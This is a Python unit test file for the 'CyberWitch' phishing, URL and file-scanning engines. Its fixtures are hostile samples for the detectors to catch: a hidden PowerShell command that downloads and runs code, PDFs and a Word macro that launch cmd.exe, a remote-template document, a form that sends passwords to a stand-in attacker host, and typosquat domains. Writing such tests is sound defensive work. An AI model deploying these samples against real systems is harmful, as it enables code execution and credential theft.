"""Unit tests for the CyberWitch detection engines (offline, no network)."""
from __future__ import annotations

import io
import unittest
import zipfile

from cyberwitch import i18n
from cyberwitch.database import Database
from cyberwitch.engines import breach, domains
from cyberwitch.engines.file_scanner import FileScanner, _EICAR, detect_type
from cyberwitch.engines.phishing import SAMPLE_PHISHING, SAMPLE_PHISHING_EN, PhishingAnalyzer
from cyberwitch.engines.threat_intel import FeedStore, normalize_url
from cyberwitch.engines.url_scanner import UrlScanner


def setUpModule():
    # these tests check the exact (French source) wording of findings
    i18n.set_language("fr")


def tearDownModule():
    i18n.set_language(i18n.DEFAULT_LANGUAGE)


def offline_url_scanner(feed=None) -> UrlScanner:
    return UrlScanner(feed=feed)


class DomainTests(unittest.TestCase):
    def test_registrable(self):
        self.assertEqual(domains.registrable_domain("a.b.example.co.uk"), "example.co.uk")
        self.assertEqual(domains.registrable_domain("login.paypal.com"), "paypal.com")
        self.assertEqual(domains.registrable_domain("evil.pages.dev"), "evil.pages.dev")
        self.assertEqual(domains.registrable_domain("x.y.s3.amazonaws.com"), "y.s3.amazonaws.com")

    def test_lookalike(self):
        self.assertIsNotNone(domains.lookalike_brand("paypa1.com"))
        self.assertIsNotNone(domains.lookalike_brand("rnicrosoft.com"))
        self.assertIsNotNone(domains.lookalike_brand("faceb00k.com"))
        self.assertIsNone(domains.lookalike_brand("paypal.com"))
        self.assertIsNone(domains.lookalike_brand("example.com"))
        self.assertIsNone(domains.lookalike_brand("ample.com"))

    def test_official(self):
        self.assertTrue(domains.is_official_for("amazon", "www.amazon.fr"))
        self.assertFalse(domains.is_official_for("amazon", "amazon-login.s3.amazonaws.com"))
        self.assertFalse(domains.is_official_for("google", "google-login.blogspot.com"))

    def test_ip(self):
        self.assertTrue(domains.is_ip_host("192.168.1.10"))
        self.assertTrue(domains.is_ip_host("3232235777"))
        self.assertFalse(domains.is_ip_host("365.com"))


class UrlTests(unittest.TestCase):
    def setUp(self):
        self.s = offline_url_scanner()

    def scan(self, url):
        return self.s.scan(url, online=False, use_cache=False)

    def test_legit(self):
        for url in ("https://www.google.com/", "https://fr.wikipedia.org/wiki/Sorci%C3%A8re",
                    "https://www.paypal.com/fr/signin", "https://github.com/python/cpython"):
            r = self.scan(url)
            self.assertEqual(r.verdict, "clean", f"{url}: {r.findings}")

    def test_brand_impersonation(self):
        r = self.scan("http://paypal.com.secure-login.verify-account.top/login")
        self.assertEqual(r.verdict, "dangerous", r.findings)

    def test_typosquat(self):
        r = self.scan("https://paypa1.com/signin")
        self.assertIn(r.verdict, ("suspicious", "dangerous"))
        self.assertTrue(any("imitant" in f.title for f in r.findings))

    def test_ip_login(self):
        r = self.scan("http://185.12.44.3/bank/login.php")
        self.assertEqual(r.verdict, "dangerous", r.findings)

    def test_userinfo(self):
        r = self.scan("https://www.google.com@evil.example/")
        self.assertTrue(any("@" in f.detail for f in r.findings))

    def test_punycode(self):
        r = self.scan("https://xn--pypal-4ve.com/")
        self.assertIn(r.verdict, ("suspicious", "dangerous"))

    def test_javascript_scheme(self):
        self.assertEqual(self.scan("javascript:alert(1)").verdict, "suspicious")

    def test_invalid(self):
        self.assertEqual(self.scan("localhost").verdict, "unknown")

    def test_feed_match(self):
        db = Database(":memory:")
        feed = FeedStore(db)
        lines = "\n".join(f"http://phish{i}.example-bad.top/login" for i in range(20))
        feed.update(fetch=lambda _u: lines)
        self.assertEqual(feed.size, 20)
        s = UrlScanner(feed=feed)
        r = s.scan("http://phish3.example-bad.top/login", online=False)
        self.assertEqual(r.verdict, "dangerous")
        r = s.scan("http://phish3.example-bad.top/other", online=False)
        self.assertIn(r.verdict, ("suspicious", "dangerous"))
        db.close()

    def test_normalize(self):
        self.assertEqual(normalize_url("HTTP://Example.COM:80/a/"), "http://example.com/a")


def make_pdf(body: bytes) -> bytes:
    return b"%PDF-1.7\n1 0 obj\n<< " + body + b" >>\nendobj\ntrailer\n<< /Root 1 0 R >>\n%%EOF"


class FileTests(unittest.TestCase):
    def setUp(self):
        self.s = FileScanner(url_checker=lambda u: UrlScanner().scan(u, online=False))

    def test_eicar(self):
        r = self.s.scan_bytes(_EICAR, "test.com")
        self.assertEqual(r.verdict, "dangerous")

    def test_plain_pdf_is_clean(self):
        pdf = make_pdf(b"/Type /Catalog /AcroForm 2 0 R /URI (https://www.wikipedia.org)")
        r = self.s.scan_bytes(pdf, "facture.pdf")
        self.assertEqual(r.verdict, "clean", r.findings)

    def test_pdf_auto_js(self):
        pdf = make_pdf(b"/OpenAction << /S /JavaScript /JS (app.alert(1)) >>")
        r = self.s.scan_bytes(pdf, "doc.pdf")
        self.assertIn(r.verdict, ("suspicious", "dangerous"))

    def test_pdf_obfuscated_launch(self):
        pdf = make_pdf(b"/OpenAction << /S /L#61unch /F (cmd.exe) >> /J#61vaScript")
        r = self.s.scan_bytes(pdf, "doc.pdf")
        self.assertEqual(r.verdict, "dangerous", r.findings)

    def test_pdf_in_compressed_stream(self):
        import zlib

        payload = zlib.compress(b"<< /OpenAction << /S /JavaScript /JS (this.print({})) >> >>")
        pdf = (b"%PDF-1.7\n1 0 obj\n<< /Length " + str(len(payload)).encode()
               + b" /Filter /FlateDecode >>\nstream\n" + payload + b"\nendstream\nendobj\n%%EOF")
        r = self.s.scan_bytes(pdf, "doc.pdf")
        self.assertTrue(any("automatiquement" in f.title for f in r.findings), r.findings)

    def test_pdf_phishing_link(self):
        pdf = make_pdf(b"/URI (http://paypal.com.secure-login.verify-account.top/login)")
        r = self.s.scan_bytes(pdf, "doc.pdf")
        self.assertTrue(any("Lien" in f.title for f in r.findings), r.findings)

    def test_double_extension(self):
        r = self.s.scan_bytes(b"MZ" + b"\x00" * 200, "facture.pdf.exe")
        self.assertEqual(r.verdict, "dangerous")

    def test_disguised_exe(self):
        r = self.s.scan_bytes(b"MZ" + b"\x00" * 200, "photo.jpg")
        self.assertEqual(r.verdict, "dangerous")

    def test_rtlo(self):
        r = self.s.scan_bytes(b"hello", "invoice‮fdp.exe")
        self.assertEqual(r.verdict, "dangerous")

    def test_text_clean(self):
        r = self.s.scan_bytes(b"Bonjour, ceci est une note.", "note.txt")
        self.assertEqual(r.verdict, "clean")

    def test_zip_with_exe(self):
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as z:
            z.writestr("scan_document.pdf.exe", b"MZ" + b"\x00" * 100)
        r = self.s.scan_bytes(buf.getvalue(), "documents.zip")
        self.assertEqual(r.verdict, "dangerous")

    def test_zip_with_eicar(self):
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as z:
            z.writestr("readme.txt", _EICAR)
        r = self.s.scan_bytes(buf.getvalue(), "archive.zip")
        self.assertEqual(r.verdict, "dangerous")

    def test_malicious_script(self):
        ps = b"powershell -nop -w hidden -enc " + b"SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIA" * 2 + \
             b"\nIEX (New-Object Net.WebClient).DownloadString('http://x/a')"
        r = self.s.scan_bytes(ps, "update.ps1")
        self.assertEqual(r.verdict, "dangerous")

    def test_docm_macro(self):
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as z:
            z.writestr("[Content_Types].xml", "<Types/>")
            z.writestr("word/vbaProject.bin",
                       b"\x00\x00Sub AutoOpen()\r\n Shell \"cmd.exe /c calc\"\r\nEnd Sub")
        r = self.s.scan_bytes(buf.getvalue(), "facture.docm")
        self.assertEqual(r.verdict, "dangerous")

    def test_remote_template(self):
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as z:
            z.writestr("[Content_Types].xml", "<Types/>")
            z.writestr("word/_rels/settings.xml.rels",
                       '<Relationships><Relationship Id="r1" Type="http://schemas.openxmlformats.org/'
                       'officeDocument/2006/relationships/attachedTemplate" '
                       'Target="http://evil.example/t.dotm" TargetMode="External"/></Relationships>')
        r = self.s.scan_bytes(buf.getvalue(), "cv.docx")
        self.assertIn(r.verdict, ("suspicious", "dangerous"))

    def test_html_credential_page(self):
        html = b"<html><form action='https://collect.evil.top/p'><input type='password'></form></html>"
        r = self.s.scan_bytes(html, "facture.html")
        self.assertIn(r.verdict, ("suspicious", "dangerous"))

    def test_detect_type(self):
        self.assertEqual(detect_type(b"%PDF-1.4"), "pdf")
        self.assertEqual(detect_type(b"MZ\x90\x00"), "exe")


class PhishingTests(unittest.TestCase):
    def setUp(self):
        url = UrlScanner()
        self.a = PhishingAnalyzer(url_checker=lambda u: url.scan(u, online=False))

    def test_sample_email(self):
        r = self.a.analyse(SAMPLE_PHISHING)
        self.assertEqual(r.verdict, "dangerous")
        cats = r.extra["categories"]
        for key in ("links", "sender", "sensitive", "manipulation"):
            self.assertTrue(cats[key], f"category {key} empty: {r.findings}")
        self.assertTrue(any(f.title == "Lien trompeur" for f in r.findings))

    def test_sample_email_english(self):
        i18n.set_language("en")
        try:
            r = self.a.analyse(SAMPLE_PHISHING_EN)
        finally:
            i18n.set_language("fr")
        self.assertEqual(r.verdict, "dangerous")
        cats = r.extra["categories"]
        for key in ("links", "sender", "sensitive", "manipulation"):
            self.assertTrue(cats[key], f"category {key} empty: {r.findings}")
        self.assertTrue(any(f.title == "Misleading link" for f in r.findings))

    def test_benign_text(self):
        r = self.a.analyse("Salut ! On se retrouve demain à 14h à la bibliothèque pour réviser"
                           " le cours de Python ? Voici le support : https://docs.python.org/3/")
        self.assertEqual(r.verdict, "clean", r.findings)

    def test_sms(self):
        r = self.a.analyse("Colissimo: votre colis est bloqué, payez les frais de livraison de 1,99"
                           " EUR immédiatement : http://colissimo-suivi.info-livraison.top/pay")
        self.assertIn(r.verdict, ("suspicious", "dangerous"))

    def test_eml_bytes_with_auth_fail(self):
        raw = (b"From: Netflix <info@netflix-billing.xyz>\r\n"
               b"Authentication-Results: mx.example; spf=fail; dkim=fail; dmarc=fail\r\n"
               b"Subject: Paiement refus\xc3\xa9\r\n\r\nMettez a jour vos informations de paiement.")
        r = self.a.analyse(raw)
        self.assertEqual(r.verdict, "dangerous")


class BreachTests(unittest.TestCase):
    def test_email_validation(self):
        self.assertTrue(breach.valid_email("a.b@example.org"))
        self.assertFalse(breach.valid_email("not-an-email"))

    def test_catalog_match(self):
        cat = breach.BreachCatalog(cache_file="unused.json")
        cat.set_entries([
            {"Name": "LinkedIn", "Title": "LinkedIn", "Domain": "linkedin.com",
             "BreachDate": "2012-05-05", "DataClasses": ["Email addresses", "Passwords"]},
            {"Name": "Other", "Title": "Other", "Domain": "other.com", "BreachDate": "2020-01-01",
             "DataClasses": ["Email addresses"]},
        ])
        found = cat.for_service("https://www.linkedin.com/feed")
        self.assertEqual(len(found), 1)
        tips = breach.recommendations(found)
        self.assertTrue(any("LinkedIn" in t for t in tips))

    def test_translate(self):
        self.assertEqual(breach.translate_classes(["Passwords"]), ["Mots de passe"])


if __name__ == "__main__":
    unittest.main()
